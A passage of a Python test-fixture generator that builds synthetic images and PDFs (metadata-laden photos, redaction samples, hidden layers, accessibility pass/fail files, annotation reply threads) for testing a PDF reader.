            (0x0117, 4, 1, struct.pack(">I", len(strip_data))),     # StripByteCounts
            (0x011A, 5, 1, rationals((dpi, 1))),                    # XResolution
            (0x011B, 5, 1, rationals((dpi, 1))),                    # YResolution
            (0x0128, 3, 1, struct.pack(">H", 2)),                   # ResolutionUnit = inch
            (0x0131, 2, len(software), software),                   # Software (private)
            (0x0132, 2, len(taken), taken),                         # DateTime (private)
            (0x013B, 2, len(artist), artist),                       # Artist (private)
        ]
        return tiff_ifd(entries, 8)

    ifd0, data0 = build(0)
    strip_offset = 8 + len(ifd0) + len(data0)
    ifd0, data0 = build(strip_offset)
    return b"MM\x00*" + struct.pack(">I", 8) + ifd0 + data0 + strip_data


def scan_bmp(width: int, height: int, bpp: int, dpi: int) -> bytes:
    """A deterministic uncompressed Windows BMP (1, 8, or 24 bpp) carrying `dpi` in pixels/meter (#689)."""
    assert bpp in (1, 8, 24)
    ppm = round(dpi / 0.0254)
    stride = ((width * bpp + 31) // 32) * 4
    if bpp == 1:
        palette = bytes([0, 0, 0, 0, 255, 255, 255, 0])
        # Alternating black/white band at top for non-trivial content
        white_row = bytes([0xFF] * ((width + 7) // 8)).ljust(stride, b"\x00")
        stripe_row = bytes([0xAA] * ((width + 7) // 8)).ljust(stride, b"\x00")
        pixels = (white_row * (height - 8)) + (stripe_row * 8)
    elif bpp == 8:
        palette = b"".join(bytes([i, i, i, 0]) for i in range(256))
        light_row = (bytes([230]) * width).ljust(stride, b"\x00")
        stripe_row = (bytes([80]) * width).ljust(stride, b"\x00")
        pixels = (light_row * (height - 8)) + (stripe_row * 8)
    else:
        palette = b""
        light_row = (bytes([245, 240, 235]) * width).ljust(stride, b"\x00")
        stripe_row = (bytes([60, 120, 200]) * width).ljust(stride, b"\x00")
        pixels = (light_row * (height - 8)) + (stripe_row * 8)

    pixel_offset = 14 + 40 + len(palette)
    file_size = pixel_offset + len(pixels)
    file_header = struct.pack("<2sIHHI", b"BM", file_size, 0, 0, pixel_offset)
    info_header = struct.pack(
        "<IIIHHIIIIII",
        40,
        width,
        height,
        1,
        bpp,
        0,
        len(pixels),
        ppm,
        ppm,
        len(palette) // 4,
        0,
    )
    return file_header + info_header + palette + pixels


def scan_corrupt_jpeg() -> bytes:
    """A truncated JPEG header used to verify the scan worker rejects malformed images and stays alive (#689)."""
    return b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x01\x01,\x01,\x00\x00\xff\xc0\x00\x04\x08\x00"


# --------------------------------------------------------------------------- a photograph (B3-04)
# A JPEG goes into a PDF as the file it is, and so does what a camera and the programs after it
# wrote into it. The batch's copy without EXIF must keep the picture and lose all of that.

PHOTO_TEXT = "Photo sample: the picture carries what the camera wrote"
PHOTO_THUMBNAIL = b"Uncropped thumbnail data"
PHOTO_COMMENT = f"Taken by {PRIVATE_AUTHOR_NAME}"


def photo_jpeg() -> bytes:
    """The stamp picture as a camera and the programs after it leave it: a JFIF header with a
    thumbnail, EXIF (make, model, time, GPS), XMP naming the author with a GPS position, a
    Multi-Picture index, IPTC naming the author, a comment, and a second picture (with EXIF of its
    own) after the end of the first."""
    jpeg = dc_only_jpeg(64, 32, stamp_picture)
    assert len(PHOTO_THUMBNAIL) == 8 * 1 * 3
    jfif = jpeg_segment(0xE0, b"JFIF\x00\x01\x01\x01\x00\x48\x00\x48\x08\x01" + PHOTO_THUMBNAIL)
    xmp = jpeg_segment(0xE1, b"http://ns.adobe.com/xap/1.0/\x00" + xmp_packet(PRIVATE_AUTHOR_NAME, PRIVATE_MODEL))
    mpf = jpeg_segment(0xE2, b"MPF\x00MM\x00*\x00\x00\x00\x08\x00\x00")
    author = PRIVATE_AUTHOR_NAME.encode()
    iptc = b"\x1c\x02\x50" + struct.pack(">H", len(author)) + author
    iptc += b"\x00" * (len(iptc) % 2)
    photoshop = jpeg_segment(0xED, b"Photoshop 3.0\x00" + b"8BIM" + struct.pack(">HHI", 0x0404, 0, len(iptc)) + iptc)
    comment = jpeg_segment(0xFE, PHOTO_COMMENT.encode())
    second = dc_only_jpeg(8, 8, stamp_picture)
    second = second[:2] + exif_app1() + second[2:]
    return jpeg[:2] + jfif + exif_app1() + xmp + mpf + photoshop + comment + jpeg[2:] + second


def benign_photo_exif() -> bytes:
    """A page with the photograph, stored as the JPEG it is (/DCTDecode), with XMP of its own."""
    doc = Document("photo-exif")
    doc.reserve_pages(1)
    picture_xmp = doc.pdf.add_stream("/Type /Metadata /Subtype /XML", xmp_packet(PRIVATE_AUTHOR_NAME, PRIVATE_MODEL))
    image = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Image /Width 64 /Height 32 /ColorSpace /DeviceRGB /BitsPerComponent 8"
        f" /Filter /DCTDecode /Metadata {picture_xmp} 0 R",
        photo_jpeg(),
    )
    doc.set_page(0, Page(
        lines=[(72, 720, 16, PHOTO_TEXT)],
        resources=f"/XObject << /Im1 {image} 0 R >> ",
        extra_content=b"\nq 256 0 0 128 72 560 cm /Im1 Do Q\n",
    ))
    return doc.build()


REDACTION_SECRET = "SECRET-ALPHA-123"


def benign_redaction_sample() -> bytes:
    """A page with secret text, note, field, link, bookmark and title for redaction testing (B2-22)."""
    doc = Document("redaction-sample")
    doc.reserve_pages(1)
    note = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [100 645 120 665] /Contents ({REDACTION_SECRET} in a note) "
        f"/Name /Note /F 4 /P {doc.page_nums[0]} 0 R >>"
    )
    widget = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Tx /T (name) /V ({REDACTION_SECRET} in a field) "
        f"/Rect [200 640 320 670] /F 4 /P {doc.page_nums[0]} 0 R /DA (/F1 12 Tf 0 g) >>"
    )
    link_annot = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Link /Rect [70 640 200 670] "
        f"/A << /S /URI /URI (https://secret-alpha-123.example/) >> /F 4 >>"
    )
    image = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Image /Width 4 /Height 4 /ColorSpace /DeviceGray /BitsPerComponent 8",
        b"@" * 16,
    )
    outline_root = doc.pdf.reserve()
    item = doc.pdf.add(
        f"<< /Title ({REDACTION_SECRET} bookmark) /Parent {outline_root} 0 R /Dest [{doc.page_nums[0]} 0 R /Fit] >>"
    )
    doc.pdf.set(outline_root, f"<< /Type /Outlines /First {item} 0 R /Last {item} 0 R /Count 1 >>")
    doc.catalog_extra = f" /Outlines {outline_root} 0 R /AcroForm << /Fields [{widget} 0 R] /DA (/F1 0 Tf 0 g) >>"
    info = doc.pdf.add(f"<< /Title ({REDACTION_SECRET} title) /Author (Jane Public) >>")

    extra_content = (
        f"BT /F1 18 Tf 72 700 Td (Public line one) Tj ET\n"
        f"BT /F1 18 Tf 72 650 Td ({REDACTION_SECRET} inside) Tj ET\n"
        f"BT /F1 18 Tf 72 600 Td (Public line two) Tj ET\n"
        f"q 120 0 0 120 250 560 cm /Im1 Do Q\n"
        f"0.1 0.3 0.9 rg 280 630 60 30 re f\n"
    ).encode("latin-1")

    doc.set_page(0, Page(
        extra_content=extra_content,
        annots=[note, widget, link_annot],
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    ))
    return doc.build(info=info)


def benign_personal_data() -> bytes:
    """Synthetic document with personal data patterns (valid & invalid) for redaction testing (#302)."""
    lines = [
        (72, 720, 14, "Personal Data Redaction Test Document"),
        (72, 690, 12, "Valid Citizen ID: A123456789 and Valid New ARC: A800000014"),
        # What stays must not contain a removed piece ("A1234", "56789" below): the check after
        # saving a redaction looks for every removed piece anywhere in the file.
        (72, 670, 12, "Invalid ID Checksum: B123456785 and Short ID: B12345"),
        (72, 640, 12, "Valid Mobile: 0912-345-678 and Plain Mobile: 0987654321"),
        (72, 620, 12, "Invalid Mobile Prefix: 0812-345-678 and Short Mobile: 09123456"),
        (72, 590, 12, "Valid Landline: 02-1234-5678 and 04-2345-6789"),
        (72, 560, 12, "Valid Email: alice.sample@example.com and Invalid: not-an-email@"),
        (72, 530, 12, "Valid Credit Card: 4111-1111-1111-1111 and Invalid Luhn: 4111-1111-1111-1112"),
        (72, 500, 12, "Valid UBN Old & New: 10458575 and New-rule Only: 04595252"),
        (72, 480, 12, "Invalid UBN Checksum: 12345679"),
        (72, 450, 12, "Wrapped Taiwan ID Part One: A1234"),
        (72, 435, 12, "56789 Wrapped Part Two"),
    ]
    return single_page_doc("personal-data", lines).build()


def benign_layers_hidden() -> bytes:
    """One page with visible text and a layer hidden via /D /OFF (#703)."""
    doc = Document("layers-hidden")
    doc.reserve_pages(1)
    ocg = doc.pdf.add("<< /Type /OCG /Name (Hidden Layer) >>")
    doc.catalog_extra = (
        f" /OCProperties << /OCGs [{ocg} 0 R]"
        f" /D << /BaseState /ON /OFF [{ocg} 0 R] /Order [{ocg} 0 R] >> >>"
    )
    doc.set_page(
        0,
        Page(
            lines=[(72, 720, 20, "Document with a hidden layer.")],
            extra_content=b"q /OC /OC1 BDC\n1 0 0 rg\n100 300 200 200 re f\nEMC Q\n",
            resources=f"/Properties << /OC1 {ocg} 0 R >> ",
        ),
    )
    return doc.build()


def benign_layers_visible() -> bytes:
    """One page with a visible layer containing a blue square (#703)."""
    doc = Document("layers-visible")
    doc.reserve_pages(1)
    ocg = doc.pdf.add("<< /Type /OCG /Name (Visible Layer) >>")
    doc.catalog_extra = (
        f" /OCProperties << /OCGs [{ocg} 0 R]"
        f" /D << /BaseState /ON /ON [{ocg} 0 R] /Order [{ocg} 0 R] >> >>"
    )
    doc.set_page(
        0,
        Page(
            lines=[(72, 720, 20, "Document with a visible layer.")],
            extra_content=b"q /OC /OC1 BDC\n0 0 1 rg\n100 300 200 200 re f\nEMC Q\n",
            resources=f"/Properties << /OC1 {ocg} 0 R >> ",
        ),
    )
    return doc.build()


def benign_layers_base_off() -> bytes:
    """One page with a layer hidden via /D /BaseState /OFF (#703)."""
    doc = Document("layers-base-off")
    doc.reserve_pages(1)
    ocg = doc.pdf.add("<< /Type /OCG /Name (Base Off Layer) >>")
    doc.catalog_extra = (
        f" /OCProperties << /OCGs [{ocg} 0 R]"
        f" /D << /BaseState /OFF /Order [{ocg} 0 R] >> >>"
    )
    doc.set_page(
        0,
        Page(
            lines=[(72, 720, 20, "Document with BaseState OFF layer.")],
            extra_content=b"q /OC /OC1 BDC\n1 0 0 rg\n100 300 200 200 re f\nEMC Q\n",
            resources=f"/Properties << /OC1 {ocg} 0 R >> ",
        ),
    )
    return doc.build()


def benign_layers_intent_design() -> bytes:
    """One page with a layer whose /Intent is /Design while /D uses /View (#703)."""
    doc = Document("layers-intent-design")
    doc.reserve_pages(1)
    ocg = doc.pdf.add("<< /Type /OCG /Name (Design Layer) /Intent /Design >>")
    doc.catalog_extra = (
        f" /OCProperties << /OCGs [{ocg} 0 R]"
        f" /D << /BaseState /ON /Intent /View /Order [{ocg} 0 R] >> >>"
    )
    doc.set_page(
        0,
        Page(
            lines=[(72, 720, 20, "Document with Design intent layer.")],
            extra_content=b"q /OC /OC1 BDC\n1 0 0 rg\n100 300 200 200 re f\nEMC Q\n",
            resources=f"/Properties << /OC1 {ocg} 0 R >> ",
        ),
    )
    return doc.build()


def benign_layers_ocmd_ve() -> bytes:
    """One page with content hidden via an OCMD /VE visibility expression (#703)."""
    doc = Document("layers-ocmd-ve")
    doc.reserve_pages(1)
    ocg = doc.pdf.add("<< /Type /OCG /Name (Base Layer) >>")
    ocmd = doc.pdf.add(f"<< /Type /OCMD /VE [/Not {ocg} 0 R] >>")
    doc.catalog_extra = (
        f" /OCProperties << /OCGs [{ocg} 0 R]"
        f" /D << /BaseState /ON /ON [{ocg} 0 R] /Order [{ocg} 0 R] >> >>"
    )
    doc.set_page(
        0,
        Page(
            lines=[(72, 720, 20, "Document with OCMD visibility expression layer.")],
            extra_content=b"q /OC /OC1 BDC\n1 0 0 rg\n100 300 200 200 re f\nEMC Q\n",
            resources=f"/Properties << /OC1 {ocmd} 0 R >> ",
        ),
    )
    return doc.build()


def benign_layers_empty_ocgs() -> bytes:
    """One page whose /OCProperties /OCGs is an empty array (#703)."""
    doc = Document("layers-empty-ocgs")
    doc.reserve_pages(1)
    doc.catalog_extra = " /OCProperties << /OCGs [] /D << /BaseState /ON >> >>"
    doc.set_page(
        0,
        Page(lines=[(72, 720, 20, "Document with empty OCGs array.")]),
    )
    return doc.build()


def _pdf_utf16be(text: str) -> str:
    return "<FEFF" + text.encode("utf-16-be").hex().upper() + ">"


def benign_layers_panel() -> bytes:
    """One page covering layer UI entries and hidden OCGs (#442):
    a label, nested visible & hidden checkboxes, a 2-option radio group, a locked layer,
    a Traditional Chinese name, a control-character name, an over-length name (>200 chars),
    and a default-hidden OCG omitted from /Order."""
    doc = Document("layers-panel")
    doc.reserve_pages(1)
    ocg_visible = doc.pdf.add("<< /Type /OCG /Name (Visible Layer) >>")
    ocg_hidden = doc.pdf.add("<< /Type /OCG /Name (Hidden Layer) >>")
    ocg_radio_a = doc.pdf.add("<< /Type /OCG /Name (Radio Option A) >>")
    ocg_radio_b = doc.pdf.add("<< /Type /OCG /Name (Radio Option B) >>")
    ocg_locked = doc.pdf.add("<< /Type /OCG /Name (Locked Layer) >>")
    ocg_cjk = doc.pdf.add(f"<< /Type /OCG /Name {_pdf_utf16be('中文圖層')} >>")
    ocg_ctrl = doc.pdf.add(f"<< /Type /OCG /Name {_pdf_utf16be('Ctrl\x07\x1f\r\n\u202eName')} >>")
    ocg_long = doc.pdf.add(f"<< /Type /OCG /Name ({'L' * 260}) >>")
    ocg_unlisted_hidden = doc.pdf.add("<< /Type /OCG /Name (Unlisted Hidden) >>")

    all_ocgs = (
        f"{ocg_visible} 0 R {ocg_hidden} 0 R {ocg_radio_a} 0 R {ocg_radio_b} 0 R "
        f"{ocg_locked} 0 R {ocg_cjk} 0 R {ocg_ctrl} 0 R {ocg_long} 0 R {ocg_unlisted_hidden} 0 R"
    )
    off_ocgs = f"{ocg_hidden} 0 R {ocg_radio_b} 0 R {ocg_unlisted_hidden} 0 R"
    order = (
        f"(Layers Group) [{ocg_visible} 0 R {ocg_hidden} 0 R] "
        f"{ocg_radio_a} 0 R {ocg_radio_b} 0 R {ocg_locked} 0 R "
        f"{ocg_cjk} 0 R {ocg_ctrl} 0 R {ocg_long} 0 R"
    )
    doc.catalog_extra = (
        f" /OCProperties << /OCGs [{all_ocgs}]"
        f" /D << /BaseState /ON /OFF [{off_ocgs}]"
        f" /Order [{order}]"
        f" /RBGroups [[{ocg_radio_a} 0 R {ocg_radio_b} 0 R]]"
        f" /Locked [{ocg_locked} 0 R] >> >>"
    )
    extra_content = (
        b"q /OC /OCVis BDC\n"
        b"0 0 1 rg 100 350 180 180 re f\n"
        b"0 0 0 rg BT /F1 14 Tf 100 560 Td (VisibleLayerText) Tj ET\n"
        b"EMC Q\n"
        b"q /OC /OCHid BDC\n"
        b"1 0 0 rg 320 350 180 180 re f\n"
        b"0 0 0 rg BT /F1 14 Tf 320 560 Td (HiddenLayerSecretText) Tj ET\n"
        b"EMC Q\n"
        b"q /OC /OCRadA BDC\n"
        b"0 0.7 0 rg 100 120 120 120 re f\n"
        b"EMC Q\n"
        b"q /OC /OCRadB BDC\n"
        b"1 0.8 0 rg 260 120 120 120 re f\n"
        b"EMC Q\n"
        b"q /OC /OCLock BDC\n"
        b"0.4 0.4 0.4 rg 420 120 80 80 re f\n"
        b"EMC Q\n"
        b"q /OC /OCUnl BDC\n"
        b"0.8 0 0.8 rg 100 600 80 40 re f\n"
        b"0 0 0 rg BT /F1 14 Tf 100 660 Td (UnlistedHiddenSecret) Tj ET\n"
        b"EMC Q\n"
    )
    doc.set_page(
        0,
        Page(
            lines=[(72, 720, 20, "Document with layers panel fixture.")],
            extra_content=extra_content,
            resources=(
                f"/Properties << /OCVis {ocg_visible} 0 R /OCHid {ocg_hidden} 0 R "
                f"/OCRadA {ocg_radio_a} 0 R /OCRadB {ocg_radio_b} 0 R "
                f"/OCLock {ocg_locked} 0 R /OCUnl {ocg_unlisted_hidden} 0 R >> "
            ),
        ),
    )
    return doc.build()


RECOGNISED_TEXT_LAYER_WORDS = [
    "Recognised text layer test",
    "Hel1o W0rld",
    "VisibleKeep",
    "ClipKeep",
    "AlphaZeroKeep",
]


def benign_recognised_text_layer() -> bytes:
    """One page with 3 Tr OCR text plus same-box 0 Tr, 7 Tr clip, alpha-0 text, link and note (#749)."""
    doc = Document("recognised-text-layer")
    doc.reserve_pages(1)
    gs_alpha0 = doc.pdf.add("<< /Type /ExtGState /ca 0 /CA 0 >>")
    link_annot = link(doc, (70, 660, 260, 695), uri_action(b"https://example.invalid/recognised"))
    note_annot = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [72 662 100 692] /Contents (Keep this note) "
        f"/Name /Note /F 4 /P {doc.page_nums[0]} 0 R >>"
    )
    extra_content = (
        "q BT /F1 16 Tf 72 670 Td 3 Tr (Hel1o W0rld) Tj ET Q\n"
        "q 0.1 0.1 0.1 rg BT /F1 12 Tf 72 670 Td 0 Tr (VisibleKeep) Tj ET Q\n"
        "q BT /F1 14 Tf 72 670 Td 7 Tr (ClipKeep) Tj ET 0.2 0.4 0.85 rg 70 664 180 26 re f Q\n"
        "q /GSAlpha0 gs BT /F1 14 Tf 72 670 Td 0 Tr (AlphaZeroKeep) Tj ET Q\n"
    ).encode("latin-1")
    doc.set_page(
        0,
        Page(
            lines=[(72, 730, 16, "Recognised text layer test")],
            extra_content=extra_content,
            annots=[link_annot, note_annot],
            resources=f"/ExtGState << /GSAlpha0 {gs_alpha0} 0 R >> ",
        ),
    )
    return doc.build()


def benign_accessibility_pass() -> bytes:
    """21-page tagged PDF that passes all ten accessibility checks (#834)."""
    doc = Document("accessibility-pass")
    page_nums = doc.reserve_pages(21)

    widget = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Tx /T (name) /TU (Full name)"
        f" /Rect [72 640 240 660] /P {page_nums[0]} 0 R /DA (/F1 12 Tf 0 g) >>"
    )
    acroform = doc.pdf.add(
        f"<< /Fields [{widget} 0 R] /DR << /Font << /F1 {doc.font} 0 R >> >> /DA (/F1 12 Tf 0 g) >>"
    )

    for i in range(21):
        if i == 0:
            doc.set_page(
                i,
                Page(
                    lines=[(72, 720, 16, "Accessible PDF sample (all checks pass)")],
                    annots=[widget],
                    extra=" /Tabs /S",
                ),
            )
        else:
            doc.set_page(i, Page(lines=[(72, 720, 14, f"Accessible page {i + 1} of 21")]))

    fig = doc.pdf.add(
        f"<< /Type /StructElem /S /Figure /Pg {page_nums[0]} 0 R /Alt (Sample diagram) >>"
    )
    th = doc.pdf.add(f"<< /Type /StructElem /S /TH /Pg {page_nums[0]} 0 R >>")
    tr = doc.pdf.add(f"<< /Type /StructElem /S /TR /K [{th} 0 R] >>")
    table = doc.pdf.add(
        f"<< /Type /StructElem /S /Table /Pg {page_nums[0]} 0 R /K [{tr} 0 R] >>"
    )
    root_elem = doc.pdf.add(
        f"<< /Type /StructElem /S /Document /K [{fig} 0 R {table} 0 R] >>"
    )
    struct_root = doc.pdf.add(f"<< /Type /StructTreeRoot /K {root_elem} 0 R >>")

    outlines = doc.pdf.reserve()
    first_bm = doc.pdf.add(
        f"<< /Title (Introduction) /Parent {outlines} 0 R /Dest [{page_nums[0]} 0 R /Fit] >>"
    )
    doc.pdf.set(
        outlines,
        f"<< /Type /Outlines /First {first_bm} 0 R /Last {first_bm} 0 R /Count 1 >>",
    )

    doc.catalog_extra = (
        f" /StructTreeRoot {struct_root} 0 R"
        " /MarkInfo << /Marked true >>"
        " /Lang (zh-TW)"
        " /ViewerPreferences << /DisplayDocTitle true >>"
        f" /Outlines {outlines} 0 R"
        f" /AcroForm {acroform} 0 R"
    )
    info = doc.pdf.add("<< /Title (Accessible Sample Document) >>")
    return doc.build(info=info)


def benign_accessibility_fail() -> bytes:
    """21-page encrypted PDF (no open password) that fails all ten accessibility checks (#834)."""
    name = "accessibility-fail-restricted"
    permissions = ALL_PERMISSIONS & ~PERM_ACCESSIBILITY
    stream = DeterministicBytes(f"Pdf-reader corpus {name}".encode("ascii"))
    file_key = stream.take(32)
    user_validation, user_key_salt = stream.take(8), stream.take(8)
    owner_validation, owner_key_salt = stream.take(8), stream.take(8)
    user_password = b""
    owner_password = b"owner"
    u_value = r6_hash(user_password, user_validation, b"") + user_validation + user_key_salt
    ue_value = aes_cbc_encrypt(r6_hash(user_password, user_key_salt, b""), bytes(16), file_key)
    o_value = r6_hash(owner_password, owner_validation, u_value) + owner_validation + owner_key_salt
    oe_value = aes_cbc_encrypt(r6_hash(owner_password, owner_key_salt, u_value), bytes(16), file_key)
    perms_block = permissions.to_bytes(4, "little", signed=True) + b"\xff" * 4 + b"Tadb" + stream.take(4)
    perms_value = aes_cbc_encrypt(file_key, bytes(16), perms_block)

    def enc_bytes(plain: bytes) -> bytes:
        iv = stream.take(16)
        return iv + aes_cbc_encrypt(file_key, iv, pkcs7_pad(plain))

    doc = Document(name)
    page_nums = doc.reserve_pages(21)

    # Page 1 (index 0): form field without /TU and page without /Tabs /S.
    field_name_enc = hex_string(enc_bytes(b"email"))
    widget = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Tx /T {field_name_enc}"
        f" /Rect [72 640 240 660] /P {page_nums[0]} 0 R >>"
    )
    acroform = doc.pdf.add(f"<< /Fields [{widget} 0 R] >>")

    # Page 2 (index 1): full-page grayscale image with no text (scan page).
    scan_img = doc.pdf.add(
        Pdf.stream(
            "/Type /XObject /Subtype /Image /Width 64 /Height 64 /ColorSpace /DeviceGray /BitsPerComponent 8",
            enc_bytes(bytes([200] * (64 * 64))),
        )
    )

    # Page 3 (index 2): annotation without /Tabs /S, plus figure without /Alt and table without /TH.
    note_annot = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [72 600 92 620] /P {page_nums[2]} 0 R >>"
    )

    for i in range(21):
        if i == 0:
            plain = text_ops([(72, 720, 16, "Accessibility fail sample page 1")])
            content = doc.pdf.add(Pdf.stream("", enc_bytes(plain)))
            doc.pdf.set(
                page_nums[i],
                f"<< /Type /Page /Parent {doc.pages_root} 0 R /MediaBox [0 0 612 792]"
                f" /Resources << /Font << /F1 {doc.font} 0 R >> >> /Contents {content} 0 R"
                f" /Annots [{widget} 0 R] >>",
            )
        elif i == 1:
            plain = b"q 612 0 0 792 0 0 cm /Im1 Do Q\n"
            content = doc.pdf.add(Pdf.stream("", enc_bytes(plain)))
            doc.pdf.set(
                page_nums[i],
                f"<< /Type /Page /Parent {doc.pages_root} 0 R /MediaBox [0 0 612 792]"
                f" /Resources << /XObject << /Im1 {scan_img} 0 R >> >> /Contents {content} 0 R >>",
            )
        elif i == 2:
            plain = text_ops([(72, 720, 14, "Accessibility fail sample page 3")])
            content = doc.pdf.add(Pdf.stream("", enc_bytes(plain)))
            doc.pdf.set(
                page_nums[i],
                f"<< /Type /Page /Parent {doc.pages_root} 0 R /MediaBox [0 0 612 792]"
                f" /Resources << /Font << /F1 {doc.font} 0 R >> >> /Contents {content} 0 R"
                f" /Annots [{note_annot} 0 R] /Tabs /R >>",
            )
        else:
            plain = text_ops([(72, 720, 14, f"Accessibility fail sample page {i + 1}")])
            content = doc.pdf.add(Pdf.stream("", enc_bytes(plain)))
            doc.pdf.set(
                page_nums[i],
                f"<< /Type /Page /Parent {doc.pages_root} 0 R /MediaBox [0 0 612 792]"
                f" /Resources << /Font << /F1 {doc.font} 0 R >> >> /Contents {content} 0 R >>",
            )

    # /StructTreeRoot without /MarkInfo /Marked true -> Check 1 fails, Checks 5 & 10 still inspect and fail.
    fig = doc.pdf.add(f"<< /Type /StructElem /S /Figure /Pg {page_nums[2]} 0 R >>")
    td = doc.pdf.add(f"<< /Type /StructElem /S /TD /Pg {page_nums[2]} 0 R >>")
    tr = doc.pdf.add(f"<< /Type /StructElem /S /TR /K [{td} 0 R] >>")
    table = doc.pdf.add(
        f"<< /Type /StructElem /S /Table /Pg {page_nums[2]} 0 R /K [{tr} 0 R] >>"
    )
    root_elem = doc.pdf.add(
        f"<< /Type /StructElem /S /Document /K [{fig} 0 R {table} 0 R] >>"
    )
    struct_root = doc.pdf.add(f"<< /Type /StructTreeRoot /K {root_elem} 0 R >>")

    doc.catalog_extra = (
        f" /StructTreeRoot {struct_root} 0 R"
        " /MarkInfo << /Marked false >>"
        f" /AcroForm {acroform} 0 R"
    )
    encrypt = doc.pdf.add(
        "<< /Filter /Standard /V 5 /R 6 /Length 256"
        " /CF << /StdCF << /Type /CryptFilter /CFM /AESV3 /AuthEvent /DocOpen /Length 32 >> >>"
        " /StmF /StdCF /StrF /StdCF"
        f" /O {hex_string(o_value)} /U {hex_string(u_value)}"
        f" /OE {hex_string(oe_value)} /UE {hex_string(ue_value)}"
        f" /P {permissions} /Perms {hex_string(perms_value)} /EncryptMetadata true >>"
    )
    return doc.build(encrypt=encrypt)


def benign_annotation_replies() -> bytes:
    """Two-page PDF exercising annotation reply threads and edge cases (B5-08, ADR 0035)."""
    doc = Document("annotation-replies")
    page_nums = doc.reserve_pages(2)

    # A bright red 20x20 appearance stream used on replies and review states so rendering tests
    # prove `set_hidden_for_editing` hides them on every render path.
    red_ap = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Form /BBox [0 0 20 20]",
        b"1 0 0 rg 0 0 20 20 re f\n",
    )

    # Page 2 target note (for cross-page /IRT test).
    page2_note = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [72 700 92 720] /P {page_nums[1]} 0 R"
        " /Contents (Page 2 target note) >>"
    )

    # 1. Highlight with author, date, and one reply.
    highlight = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Highlight /Rect [72 690 220 710] /P {page_nums[0]} 0 R"
        " /QuadPoints [72 710 220 710 72 690 220 690] /C [1 0.92 0]"
        " /T (Reviewer A) /M (D:20261124103000+08'00') >>"
    )
    hl_reply = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [72 690 92 710] /P {page_nums[0]} 0 R"
        f" /IRT {highlight} 0 R /Contents (Reply on highlight)"
        " /T (Bob) /CreationDate (D:20261124104500Z)"
        f" /AP << /N {red_ap} 0 R >> >>"
    )

    # 2. Parent note with 2-level reply thread, review state, and long/bidi author & text.
    parent_note = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [72 640 92 660] /P {page_nums[0]} 0 R"
        " /Contents (Parent discussion note) /T (Reviewer A) /CreationDate (D:20261124103500Z) >>"
    )
    reply1 = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [300 640 320 660] /P {page_nums[0]} 0 R"
        f" /IRT {parent_note} 0 R /Contents (First reply)"
        " /T (Bob) /M (D:20261124110000+08'00')"
        f" /AP << /N {red_ap} 0 R >> >>"
    )
    bidi_author = utf16_hex("Alice\u202eHidden\u202c")
    reply2 = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [340 640 360 660] /P {page_nums[0]} 0 R"
        f" /IRT {reply1} 0 R /RT /R /Contents (Nested reply)"
        f" /T {bidi_author} /M (not-a-valid-date)"
        f" /AP << /N {red_ap} 0 R >> >>"
    )
    review_state = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [380 640 400 660] /P {page_nums[0]} 0 R"
        f" /IRT {parent_note} 0 R /State (Accepted) /StateModel (Review)"
        " /Contents (Accepted set by Reviewer A) /T (Reviewer A)"
        f" /AP << /N {red_ap} 0 R >> >>"
    )
    long_author = "A" * 1500
    long_text = "B" * 5000
    long_reply = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [420 640 440 660] /P {page_nums[0]} 0 R"
        f" /IRT {parent_note} 0 R /Contents {pdf_string(long_text)}"
        f" /T {pdf_string(long_author)}"
        f" /AP << /N {red_ap} 0 R >> >>"
    )

    # 3. /RT /Group -> standalone note, not a reply.
    grouped_note = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [120 640 140 660] /P {page_nums[0]} 0 R"
        f" /IRT {parent_note} 0 R /RT /Group /Contents (Grouped note) >>"
    )

    # 4. /IRT pointing to a non-existent object -> standalone note.
    dangling_note = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [160 640 180 660] /P {page_nums[0]} 0 R"
        " /IRT 99999 0 R /Contents (Dangling IRT note) >>"
    )

    # 5. /IRT pointing to an annotation on page 2 -> standalone note.
    cross_page_note = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [200 640 220 660] /P {page_nums[0]} 0 R"
        f" /IRT {page2_note} 0 R /Contents (Cross-page IRT note) >>"
    )

    # 6. Mutual /IRT cycle -> both stay standalone notes.
    cycle_a = doc.pdf.reserve()
    cycle_b = doc.pdf.reserve()
    doc.pdf.set(
        cycle_a,
        f"<< /Type /Annot /Subtype /Text /Rect [240 640 260 660] /P {page_nums[0]} 0 R"
        f" /IRT {cycle_b} 0 R /Contents (Cycle A) >>",
    )
    doc.pdf.set(
        cycle_b,
        f"<< /Type /Annot /Subtype /Text /Rect [280 640 300 660] /P {page_nums[0]} 0 R"
        f" /IRT {cycle_a} 0 R /Contents (Cycle B) >>",
    )

    # 7. Deep reply chain (> 64 levels): depths 1..=64 attach to deep_root; 65 & 66 stay standalone.
    deep_root = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Text /Rect [72 560 92 580] /P {page_nums[0]} 0 R"
        " /Contents (Deep root) >>"
    )
    deep_chain: list[int] = []
    prev = deep_root
    for depth in range(1, 67):
        node = doc.pdf.add(
            f"<< /Type /Annot /Subtype /Text /Rect [72 560 92 580] /P {page_nums[0]} 0 R"
            f" /IRT {prev} 0 R /Contents (Depth {depth}) >>"
        )
        deep_chain.append(node)
        prev = node

    page1_annots = [
        highlight,
        hl_reply,
        parent_note,
        reply1,
        reply2,
